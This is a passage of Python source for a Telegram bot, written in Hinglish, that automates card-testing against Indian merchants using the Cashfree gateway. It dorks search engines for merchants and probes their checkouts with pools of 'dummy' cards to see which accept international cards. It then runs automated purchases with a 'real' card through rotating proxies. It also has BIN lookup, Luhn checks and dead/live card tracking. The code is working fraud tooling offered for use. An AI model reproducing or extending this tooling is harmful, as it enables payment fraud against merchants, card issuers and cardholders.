        txt += (f"⚠️ Cashfree ke bajaye DUSRA gateway khul gaya — yeh result "
                f"ignore karo (site ka verdict nahi hai).\n{res.get('note','')[:160]}")
    elif st == "NO_CF_OPTION":
        txt += ("Cashfree option select nahi ho paya — payment dusre gateway pe "
                "default reh gaya, isliye card test valid nahi.\n"
                "Dobara try karo (proxy badal ke bhi).")
    elif st == "NO_CART":
        txt += "Cart mein item add nahi hua — product page/size issue."
    elif st == "NO_CHECKOUT":
        txt += "Checkout page nahi khula — site ne block kiya ya layout alag hai."
    elif st == "NO_CARD_FORM":
        txt += "Checkout pe card form nahi mila (UPI-first ho sakta hai). Screenshot dekho."
    elif st == "ERR":
        txt += f"Error: {res.get('signal','')}"
    else:
        txt += f"Koi clear signal nahi. {res.get('note','')}"
    txt += f"\n\nHost: {item['host']}"
    if res.get("shot") and os.path.exists(res["shot"]):
        with open(res["shot"], "rb") as ph:
            await bot.send_photo(chat_id, ph, caption=txt[:1000])
    else:
        await bot.send_message(chat_id, txt[:4000])

# ─────────────────────── telegram ───────────────────────
WELCOME = (
    "◆ FULL-AUTO CASHFREE BOT ◆\n\n"
    "Sab Telegram se — koi browser/VNC nahi, koi website nahi khulti.\n"
    "Bare buttons dabao:\n\n"
    "🕵️ 1. HUNT → naye merchants dhundo (dork+verify)\n"
    "🌐 2. PROXIES → proxy add/list\n"
    "🧪 3. DUMMY CARD → no-balance card set karo\n"
    "🔎 4. AUTO-PROBE → saari sites pe INTL ON/OFF\n"
    "💳 5. REAL CARD → apna card set karo\n"
    "🚀 6. AUTO-TEST → sirf ON wali pe real card\n"
    "📊 7. REPORT / 8. LOCK")

def main_menu():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🕵️ HUNT (dhundo)", callback_data="m:hunt")],
        [InlineKeyboardButton("🧪 DUMMY CARD", callback_data="c:cardd"),
         InlineKeyboardButton("💳 REAL CARD", callback_data="c:card")],
        [InlineKeyboardButton("🔎 AUTO-PROBE (sab sites)", callback_data="m:autoprobe")],
        [InlineKeyboardButton("🚀 AUTO-TEST (sirf ON)", callback_data="m:autotest")],
        [InlineKeyboardButton("🌐 PROXIES", callback_data="m:proxies"),
         InlineKeyboardButton("📋 LIST", callback_data="m:list")],
        [InlineKeyboardButton("📊 REPORT", callback_data="r:1"),
         InlineKeyboardButton("🔒 LOCK", callback_data="m:lock")],
    ])

def report_text(q):
    tot = len(q)
    cf = [x for x in q if x["cf"]]
    on = [x for x in q if x.get("tested") in ("INTL_ON_OTP", "INTL_ON_3DS")]
    off = [x for x in q if x.get("tested") == "DECLINED"]
    pur = [x for x in q if x.get("tested") == "PURCHASED"]
    done = [x for x in q if x.get("tested")]
    p_on = [x for x in q if x.get("probe") == "ON"]
    p_off = [x for x in q if x.get("probe") == "OFF"]
    p_done = [x for x in q if x.get("probe") in ("ON", "OFF", "MAYBE", "UNKNOWN")]
    return (f"◆ DASHBOARD\n\n"
            f"Queue: {tot}  |  Cashfree confirmed: {len(cf)}\n"
            f"Probe: {len(p_done)} done → 🟢 ON {len(p_on)} | 🔴 OFF {len(p_off)}\n"
            f"Real test: {len(done)} → ✅ ON {len(on)} | ❌ OFF {len(off)} | 🏆 PURCHASED {len(pur)}\n"
            f"Submissions today: {submissions_today()}/{DAILY_CAP}\n"
            f"Dummy: {mask_card(load_dcard())}\n"
            f"Real: {mask_card(load_card())}\n"
            f"Lock: {'ON (band)' if locked() else 'OFF (chalta hai)'}")

async def start_cmd(u, c):
    await u.message.reply_text(WELCOME, reply_markup=main_menu())

async def card_cmd(u, c):
    card = load_card()
    if card_set(card):
        kb = InlineKeyboardMarkup([[
            InlineKeyboardButton("🔁 Change card", callback_data="c:card"),
            InlineKeyboardButton("🗑 Delete", callback_data="c:carddel")]])
        await u.message.reply_text(
            f"💳 REAL card set hai: {mask_card(card)}\nexp {card['expiry']}",
            reply_markup=kb)
        return
    await u.message.reply_text(
        "💳 Apna REAL card ek message mein bhejo:\n\n"
        "NUMBER / MMYY / CVV / NAME ON CARD\n\n"
        "Example: 4111111111111111 / 1227 / 123 / RAHUL SINGH\n\n"
        "⚠️ Yeh sirf /autotest aur /test ke liye hai. "
        "Message chat history mein rahega — private chat use karo.")

async def cards_cmd(u, c):
    """Saare cards + unki full BIN detail (bank, country, type, prepaid)."""
    pool = load_dcards()
    real = load_card()
    L = ["◆ CARDS & BIN DETAIL", ""]
    if card_set(real):
        d = bin_detail(real["number"]) or {}
        L += ["💳 REAL CARD:",
              f"  {mask_card(real)}  exp {real.get('expiry','?')}",
              f"  {d.get('brand','?')} {d.get('type','?')} {d.get('category','')}".strip(),
              f"  Bank: {d.get('issuer','?')}",
              f"  Country: {d.get('country','?')} ({d.get('cc','?')})",
              ""]
    else:
        L += ["💳 REAL CARD: set nahi (/card)", ""]

    live = [x for x in pool if not x.get("dead")]
    L.append(f"🧪 DUMMY POOL: {len(live)} live / {len(pool)} total")
    for i, x in enumerate(pool, 1):
        d = bin_detail(x["number"]) or {}
        state = "💀 DEAD" if x.get("dead") else "✅ live"
        L += [f"{i}. {mask_card(x)} exp {x.get('expiry','?')} — {state}",
              f"   {d.get('brand','?')} {d.get('type','?')} {d.get('category','')}".strip(),
              f"   {d.get('issuer','?')[:40]} | {d.get('cc','?')}"]
    if not pool:
        L.append("  (khali — /cardd se add karo)")
    db = load_bin_db()
    L += ["", f"📚 BIN DB: {len(db):,} entries (local, no API)"]
    await u.message.reply_text("\n".join(L)[:4000])


async def bin_cmd(u, c):
    """BIN lookup — full detail local 374k DB se."""
    if not c.args:
        await u.message.reply_text("Usage: /bin 410837  (ya poora card number)")
        return
    q = re.sub(r"\D", "", " ".join(c.args))
    if len(q) < 6:
        await u.message.reply_text("❌ Kam se kam 6 digits do")
        return
    d = bin_detail(q)
    if not d:
        await u.message.reply_text(
            f"❌ BIN {q[:8]} database mein nahi mila.\n"
            f"(DB: {len(load_bin_db()):,} entries — kuch naye/8-digit BINs missing hain)")
        return
    # Luhn check bhi
    luhn_ok = "—"
    if len(q) >= 13:
        tot = 0
        for i, ch in enumerate(reversed(q)):
            dd = int(ch)
            if i % 2 == 1:
                dd *= 2
                if dd > 9: dd -= 9
            tot += dd
        luhn_ok = "✅ valid" if tot % 10 == 0 else "❌ invalid"
    await u.message.reply_text(
        f"💳 BIN {q[:6]}\n\n"
        f"Brand   : {d.get('brand','?')}\n"
        f"Type    : {d.get('type','?')}\n"
        f"Category: {d.get('category') or '—'}\n"
        f"Bank    : {d.get('issuer','?')}\n"
        f"Country : {d.get('country','?')} ({d.get('cc','?')})\n"
        + (f"Luhn    : {luhn_ok}\n" if luhn_ok != "—" else ""))


async def cardd_cmd(u, c):
    pool = load_dcards()
    live = [x for x in pool if not x.get("dead")]
    if pool:
        L = ["🧪 DUMMY CARD POOL:"]
        for i, x in enumerate(pool, 1):
            m = "💀 DEAD" if x.get("dead") else "✅ live"
            L.append(f"{i}. {mask_card(x)} exp {x.get('expiry','?')} — {m}")
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("➕ Add card", callback_data="c:cardd")],
            [InlineKeyboardButton("🔄 Dead reset (sab live)", callback_data="c:carddreset"),
             InlineKeyboardButton("🗑 Pool clear", callback_data="c:cardddel")]])
        await u.message.reply_text("\n".join(L), reply_markup=kb)
        return
    await u.message.reply_text(
        "🧪 Dummy card bhejo (no-balance / insufficient wale):\n\n"
        "NUMBER | MM/YY | CVV   (naam chahiye nahi)\n\n"
        "Example: 5251079445626533|10/27|060\n\n"
        "⚠️ Ek baar mein EK card. Bas /cardd daal kar naya bhejo.\n"
        "⚠️ 'insufficient funds' aaye = site INTERNATIONAL ON hai.\n"
        "⚠️ 'unsupported card' aaye = OFF. Invalid/expired = agla card.")

# card input state
async def text_handler(u, c):
    ud = c.user_data
    if ud.get("expect_card") or ud.get("expect_dcard"):
        want_d = ud.get("expect_dcard", False)
        ud["expect_card"] = False
        ud["expect_dcard"] = False
        t = (u.message.text or "").strip()
        card, err = parse_card_line(t)
        if err:
            await u.message.reply_text(err)
            return
        if want_d:
            pool = load_dcards()
            if any(x["number"] == card["number"] for x in pool):
                await u.message.reply_text("❌ Yeh card pool mein already hai.")
                return
            card["dead"] = False
            pool.append(card)
            save_dcards(pool)
            await u.message.reply_text(f"✅ Dummy added: {mask_card(card)} exp {card['expiry']}\n"
                                       f"Pool mein ab {len(pool)} cards. Naya card add karne ke liye /cardd.")
        else:
            save_card(card)
            await u.message.reply_text(f"✅ REAL card saved: {mask_card(card)} exp {card['expiry']}\n"
                                       "(card.json mein hai, chmod 600)\nAb AUTO-TEST dabao.")
        return
    t = (u.message.text or "").strip()
    if re.match(r"^https?://", t):
        url = norm_url(t)
        if url:
            await u.message.reply_text("⏳ Scanning... (10-30s)")
            s = await asyncio.to_thread(scan_site, url)
            item = await asyncio.to_thread(queue_add, url, s)
            await u.message.reply_text(fmt_scan(s) + f"\n\nQueue status: {item['status']} "
                                             f"(#{len(load_queue())})")

async def add_cmd(u, c):
    if not c.args:
        await u.message.reply_text("Usage: /add https://site.com")
        return
    url = norm_url(c.args[0])
    if not url:
        await u.message.reply_text("❌ Invalid URL")
        return
    await u.message.reply_text("⏳ Scanning... (10-30s)")
    s = await asyncio.to_thread(scan_site, url)
    item = await asyncio.to_thread(queue_add, url, s)
    await u.message.reply_text(fmt_scan(s) + f"\n\nQueue status: {item['status']} (#{len(load_queue())})")

async def list_cmd(u, c):
    q = load_queue()
    if not q:
        await u.message.reply_text("Queue khali hai. HUNT dabao ya /add <url>")
        return
    L = ["◆ QUEUE   (P = probe, T = real test)"]
    for i, x in enumerate(q, 1):
        p = x.get("probe", "")
        pt = {"ON": "🟢ON", "OFF": "🔴OFF", "MAYBE": "🤔", "UNKNOWN": "❓"}.get(p, "·")
        t = {"INTL_ON_OTP": "✅ON", "INTL_ON_3DS": "✅ON", "DECLINED": "❌OFF",
             "PURCHASED": "🏆BUY", "CAPTCHA": "🤖", "NO_CARD_FORM": "📝",
             "NO_RESULT": "❓"}.get(x.get("tested"), "·")
        mark = "💰" if x.get("cheapest") else "  "
        L.append(f"{i}. P:{pt} T:{t} {mark} {x['host']}"
                 + (f"  ₹{x['cheapest'][0]:.0f}" if x.get("cheapest") else ""))
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton(f"💳 TEST #{i} — {q[i-1]['host'][:20]}",
                              callback_data=f"go:{q[i-1]['host']}")
         for i in range(1, min(len(q), 3) + 1)]] +
        [[InlineKeyboardButton("📊 REPORT", callback_data="r:1")]])
    await u.message.reply_text("\n".join(L)[:4000], reply_markup=kb)

async def autoprobe_cmd(u, c):
    """Saari un-probed (ya MAYBE/UNKNOWN) CF sites pe dummy card se probe."""
    if not pick_dcard():
        await u.message.reply_text("Pehle DUMMY CARD button se dummy cards add karo.",
                                   reply_markup=InlineKeyboardMarkup([[
        InlineKeyboardButton("🧪 DUMMY CARD ABHI SET KRO", callback_data="c:cardd")]]))
        return
    if locked():
        await u.message.reply_text("🔒 Bot locked hai. LOCK button se kholo.")
        return
    q = load_queue()
    todo = [x for x in q if x.get("cf") and x.get("probe") in (None, "MAYBE", "UNKNOWN")]
    if not todo:
        await u.message.reply_text("Sab CF sites already probe ho chuki hain.\n"
                                   "Nayi site /add karo, ya HUNT se queue badhao.")
        return
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton(f"✅ CONFIRM — {len(todo)} sites PROBE (dummy card)",
                              callback_data="go:ALL"),
         InlineKeyboardButton("✖ Cancel", callback_data="x:1")]])
    await u.message.reply_text(
        f"🔎 AUTO-PROBE: {len(todo)} CF sites pe dummy card se check:\n"
        + "\n".join(f"  • {x['host']}" for x in todo[:8])
        + ("\n  ..." if len(todo) > 8 else "") +
        f"\n\nHar site pe ~3 min (product→cart→checkout→dummy card→Pay). "
        f"Verdict: INSUFFICIENT=ON, UNSUPPORTED=OFF.\n"
        f"Submissions left today: {DAILY_CAP - submissions_today()}",
        reply_markup=kb)

async def autotest_cmd(u, c):
    """Sirf probe=ON wali sites pe real card se test."""
    if not card_set(load_card()):
        await u.message.reply_text("Pehle REAL CARD button se apna card set karo.",
                                   reply_markup=InlineKeyboardMarkup([[
        InlineKeyboardButton("💳 REAL CARD ABHI SET KRO", callback_data="c:card")]]))
        return
    if locked():
        await u.message.reply_text("🔒 Bot locked hai. LOCK button se kholo.")
        return
    q = load_queue()
    todo = [x for x in q if x.get("probe") == "ON"
            and x.get("tested") not in ("INTL_ON_OTP", "INTL_ON_3DS", "PURCHASED")]
    if not todo:
        await u.message.reply_text("Koi ON site nahi jo untested ho.\n"
                                   "Pehle AUTO-PROBE chalao (dummy card se ON dhundo).")
        return
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton(f"✅ CONFIRM — {len(todo)} sites pe REAL CARD",
                              callback_data="go2:ALL"),
         InlineKeyboardButton("✖ Cancel", callback_data="x:1")]])
    await u.message.reply_text(
        f"🚀 AUTO-TEST: sirf ON wali sites pe REAL CARD ({mask_card(load_card())}):\n"
        + "\n".join(f"  • {x['host']}  {('₹' + format(x['cheapest'][0], '.0f')) if x.get('cheapest') else ''}"
                    for x in todo[:8])
        + ("\n  ..." if len(todo) > 8 else "") +
        "\n\n⚠️ HAR SITE pe real attempt. OTP aate hi bot khud ruk jayega (no purchase).\n"
        f"⚠️ Success = REAL PURCHASE (paisa katega). Submissions left: "
        f"{DAILY_CAP - submissions_today()}",
        reply_markup=kb)

async def hunt_cmd(u, c):
    m = await u.message.reply_text("🔎 Dorking shuru...\n"
        "8 dorks × 2 engines → domains → verify. 2-5 min lagega.")
    ranked, checked, new = await asyncio.to_thread(hunt, 8)
    if new:
        L = [f"✅ {len(new)} NAYE verified Cashfree merchants queue mein:"]
        for it in new:
            p = f" ₹{it['cheapest'][0]:.0f}" if it.get("cheapest") else ""
            L.append(f"  • {it['host']}{p}  ({len(it['intl'])} intl signals)")
        L.append(f"\n(checked {checked}, candidates {len(ranked)})\n/list se dekho")
    else:
        L = [f"Is round naye CF merchants nahi mile (checked {checked}).",
             f"Candidates top: {', '.join(ranked[:8])}"]
        L.append("DDG/Bing is VPS IP se block ho rahe ho sakta hai — proxy add karke try "
                 "ya /add se manually.")
    await m.edit_text("\n".join(L)[:4000])

async def test_cmd(u, c):
    q = load_queue()
    if not c.args:
        await u.message.reply_text("/list dekho, phir /test <#>")
        return
    try:
        i = int(c.args[0]) - 1
    except ValueError:
        return
    if 0 <= i < len(q):
        await offer_confirm(u, q[i])

async def offer_confirm(u, item):
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("✅ CONFIRM TEST (card use hoga)",
                              callback_data=f"go:{item['host']}"),
         InlineKeyboardButton("✖ Cancel", callback_data="x:1")]])
    card_note = mask_card(load_card()) if load_card() else "⚠️ CARD SET NAHI HAI (/card)"
    await u.message.reply_text(
        f"Site: {item['host']}\n"
        f"Cheapest: {('₹' + format(item['cheapest'][0], '.0f')) if item.get('cheapest') else '?'}\n"
        f"Card: {card_note}\n\n"
        "✅ = bot card DAAL ke PAY dabayega. OTP aane pe khud ruk jayega.\n"
        "⚠️ Real attempt hai (fraud score badhta hai). Daily cap "
        f"{submissions_today()}/{DAILY_CAP} used.",
        reply_markup=kb)

async def _probe_worker(chat_id, bot, item):
    """Ek worker = ek site pe dummy probe. Semaphore se bounded."""
    async with WORKER_SEM:
        try:
            return await run_probe(chat_id, bot, item)
        except Exception as e:
            try:
                await bot.send_message(chat_id, f"💥 worker error {item['host']}: {str(e)[:80]}")
            except Exception:
                pass
            return "UNKNOWN"

async def run_autoprobe_batch(chat_id, bot):
    """Dummy card se saari un-probed CF sites probe karo — MAX_WORKERS parallel."""
    q = load_queue()
    todo = [x for x in q if x.get("cf") and x.get("probe") in (None, "MAYBE", "UNKNOWN")]
    if not todo:
        await bot.send_message(chat_id, "Sab sites already probe ho chuki hain.")
        return
    todo = todo[:min(len(todo), DAILY_CAP - submissions_today())]
    if not todo:
        await bot.send_message(chat_id, f"⛔ Daily cap poora. Kal phir.")
        return
    await bot.send_message(chat_id,
        f"🚀 AUTO-PROBE: {len(todo)} sites, {MAX_WORKERS} workers parallel.\n"
        f"Har worker alag browser — hang/alag-fail isolate hota hai.")
    results = await asyncio.gather(
        *[_probe_worker(chat_id, bot, item) for item in todo])
    on = results.count("ON")
    off = results.count("OFF")
    await bot.send_message(chat_id,
        f"◆ AUTO-PROBE DONE: {len(todo)} sites → 🟢 ON {on} | 🔴 OFF {off}\n"
        + (f"\nAb AUTO-TEST dabao — sirf {on} ON wali pe real card jayega." if on
           else "\nKoi ON nahi mila. Nayi sites /hunt ya /add karo."))

async def _autotest_worker(chat_id, bot, item, card):
    async with WORKER_SEM:
        try:
            return await do_test_flow(chat_id, bot, item, card=card, label="REAL TEST")
        except Exception as e:
            try:
                await bot.send_message(chat_id, f"💥 worker error {item['host']}: {str(e)[:80]}")
            except Exception:
                pass
            return "ERR"

async def run_autotest_batch(chat_id, bot):
    """Sirf probe=ON sites pe real card se test karo — MAX_WORKERS parallel."""
    card = load_card()
    q = load_queue()
    todo = [x for x in q if x.get("probe") == "ON"
            and x.get("tested") not in ("INTL_ON_OTP", "INTL_ON_3DS", "PURCHASED")]
    if not todo:
        await bot.send_message(chat_id, "Koi ON+untested site nahi.")
        return
    todo = todo[:min(len(todo), DAILY_CAP - submissions_today())]
    if not todo:
        await bot.send_message(chat_id, f"⛔ Daily cap poora. Kal phir.")
        return
    await bot.send_message(chat_id,
        f"🚀 AUTO-TEST: {len(todo)} ON sites, {MAX_WORKERS} workers parallel "
        f"(real card {mask_card(card)}).")
    await asyncio.gather(
        *[_autotest_worker(chat_id, bot, item, card) for item in todo])
    await bot.send_message(chat_id,
        f"◆ AUTO-TEST DONE: {len(todo)} sites. /report se pura dashboard dekho.")

async def cb(u, c):
    q = u.callback_query
    await q.answer()
    d = q.data
    chat_id = u.effective_chat.id
    bot = c.bot
    if d == "x:1":
        await q.message.reply_text("Cancelled.")
    elif d == "go:ALL":
        # AUTO-PROBE confirmed (dummy card, saari un-probed CF sites)
        try:
            await q.message.delete()
        except Exception:
            pass
        await run_autoprobe_batch(chat_id, bot)
    elif d == "go2:ALL":
        # AUTO-TEST confirmed (real card, sirf ON wali)
        try:
            await q.message.delete()
        except Exception:
            pass
        await run_autotest_batch(chat_id, bot)
    elif d.startswith("go:"):
        host = d[3:]
        item = next((x for x in load_queue() if x["host"] == host), None)
        if not item:
            await q.message.reply_text("❌ Queue mein nahi mila")
            return
        try:
            await q.message.delete()
        except Exception:
            pass
        await do_test_flow(chat_id, bot, item)
    elif d == "c:card":
        c.user_data["expect_card"] = True
        await q.message.reply_text("💳 Naya REAL card bhejo: NUMBER / MMYY / CVV / NAME")
    elif d == "c:carddel":
        save_card({})
        await q.message.reply_text("🗑 Real card delete ho gaya.")
    elif d == "c:cardd":
        c.user_data["expect_dcard"] = True
        await q.message.reply_text("🧪 Naya dummy card bhejo: NUMBER | MM/YY | CVV")
    elif d == "c:cardddel":
        save_dcards([])
        save_dcard({})
        await q.message.reply_text("🗑 Dummy pool clear ho gaya.")
    elif d == "c:carddreset":
        pool = load_dcards()
        for x in pool:
            x["dead"] = False
        save_dcards(pool)
        await q.message.reply_text(f"🔄 Sab {len(pool)} cards ab LIVE hain.")
    elif d == "r:1":
        await q.message.reply_text(report_text(load_queue()), reply_markup=main_menu())
    elif d == "m:hunt":
        await hunt_cmd(u, c)
    elif d == "m:list":
        await list_cmd(u, c)
    elif d == "m:proxies":
        await proxies_cmd(u, c)
    elif d == "m:lock":
        await lock_cmd(u, c)
    elif d == "m:autoprobe":
        await autoprobe_cmd(u, c)
    elif d == "m:autotest":
        await autotest_cmd(u, c)

async def report_cmd(u, c):
    await u.message.reply_text(report_text(load_queue()))

async def proxies_cmd(u, c):
    ps = load_proxies()
    if not ps:
        await u.message.reply_text("Koi proxy nahi.\n/proxyadd http://user:pass@host:port hq")
        return
    L = ["🌐 PROXIES (card test pe random rotate):"]
    for i, x in enumerate(ps, 1):
        L.append(f"{i}. {'👑HQ' if x.get('hq') else '   '} {x['server'].split('@')[-1]}")
    await u.message.reply_text("\n".join(L))

async def proxyadd_cmd(u, c):
    if not c.args:
        await u.message.reply_text(
            "Usage:\n"
            "/proxyadd host:port:user:pass  [hq]\n"
            "/proxyadd http://user:pass@host:port  [hq]\n\n"
            "Example:\n/proxyadd p104.instantproxies.com:9043:8888:mypass hq")
        return
    p = c.args[0].strip()
    hq = any(a.lower() == "hq" for a in c.args[1:])
    px = parse_proxy(p)
    if not px:
        await u.message.reply_text("❌ Proxy parse nahi hua")
        return
    ps = load_proxies()
    key = px["server"]
    for x in ps:
        old = parse_proxy(x["server"]) or {}
        if old.get("server") == key:
            x["hq"], x["server"] = hq, p
            save_proxies(ps)
            await u.message.reply_text("✓ updated")
            return
    ps.append({"server": p, "hq": hq})
    save_proxies(ps)
    await u.message.reply_text(
        f"✓ added ({'👑 HQ' if hq else 'rotate-pool'}) — total {len(ps)}\n"
        f"   {px['server']}" + (f" (auth: {px.get('username')})" if px.get("username") else ""))

async def proxydel_cmd(u, c):
    if not c.args: return
    try:
        i = int(c.args[0]) - 1
    except ValueError:
        return
    ps = load_proxies()
    if 0 <= i < len(ps):
        ps.pop(i)
        save_proxies(ps)
        await u.message.reply_text(f"✓ deleted, total {len(ps)}")

async def lock_cmd(u, c):
    cur = load_json(LOCK_F, {"on": False})
    cur["on"] = not cur.get("on", False)
    save_json(LOCK_F, cur)
    await u.message.reply_text("🔒 LOCK ON — koi test nahi chalega" if cur["on"]
                               else "🔓 LOCK OFF — testing on")

# ─────────────────────── selftest (no telegram) ───────────────────────
def selftest():
    print("— SELFTEST: public scan —")
    for url in sys.argv[2:]:
        s = scan_site(url)
        print(json.dumps({k: s[k] for k in ("url", "ok", "platform", "cashfree",
                                            "cf_marker", "intl", "cheapest")},
                         indent=1, ensure_ascii=False))

def main():
    if len(sys.argv) >= 2 and sys.argv[1] == "--selftest":
        selftest()
        return
    token = os.environ.get("BOT_TOKEN")
    if not token:
        print("BOT_TOKEN env set karo (BotFather)")
        return
    app = Application.builder().token(token).build()
    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("card", card_cmd))
    app.add_handler(CommandHandler("cardd", cardd_cmd))
    app.add_handler(CommandHandler("cards", cards_cmd))
    app.add_handler(CommandHandler("bin", bin_cmd))
    app.add_handler(CommandHandler("add", add_cmd))
    app.add_handler(CommandHandler("list", list_cmd))
    app.add_handler(CommandHandler("hunt", hunt_cmd))
    app.add_handler(CommandHandler("test", test_cmd))
    app.add_handler(CommandHandler("autoprobe", autoprobe_cmd))
    app.add_handler(CommandHandler("autotest", autotest_cmd))
    app.add_handler(CommandHandler("report", report_cmd))
    app.add_handler(CommandHandler("proxies", proxies_cmd))
    app.add_handler(CommandHandler("proxyadd", proxyadd_cmd))
    app.add_handler(CommandHandler("proxydel", proxydel_cmd))
    app.add_handler(CommandHandler("lock", lock_cmd))
    app.add_handler(CallbackQueryHandler(cb))
    from telegram.ext import MessageHandler, filters
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, text_handler))
    print("◆ FULL-AUTO CASHFREE BOT running ◆")
    app.run_polling()

if __name__ == "__main__":
    main()
